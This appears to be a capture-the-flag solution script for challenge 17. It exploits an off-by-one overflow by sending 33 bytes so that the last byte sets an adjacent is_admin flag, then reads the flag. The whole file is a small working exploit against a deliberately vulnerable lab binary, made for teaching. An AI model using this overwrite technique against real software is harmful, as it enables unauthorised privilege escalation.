"""17 Off-by-one: the loop copies up to 33 bytes into name[32]; the 33rd lands in is_admin."""
from common import start, chall, step, show, done, find_flag, protections

elf, _, _ = chall("17")
show("protections", protections(elf))
step("All mitigations are on, and none of them matter: the bug changes a variable, not control flow")
_, io = start("17")
io.sendlineafter(b"32): ", b"A" * 32)
show("32 bytes", io.recvall(timeout=2).strip())
_, io = start("17")
io.sendlineafter(b"32): ", b"A" * 32 + b"\x01")
out = io.recvall(timeout=2)
show("33 bytes", out)
done(find_flag(out))
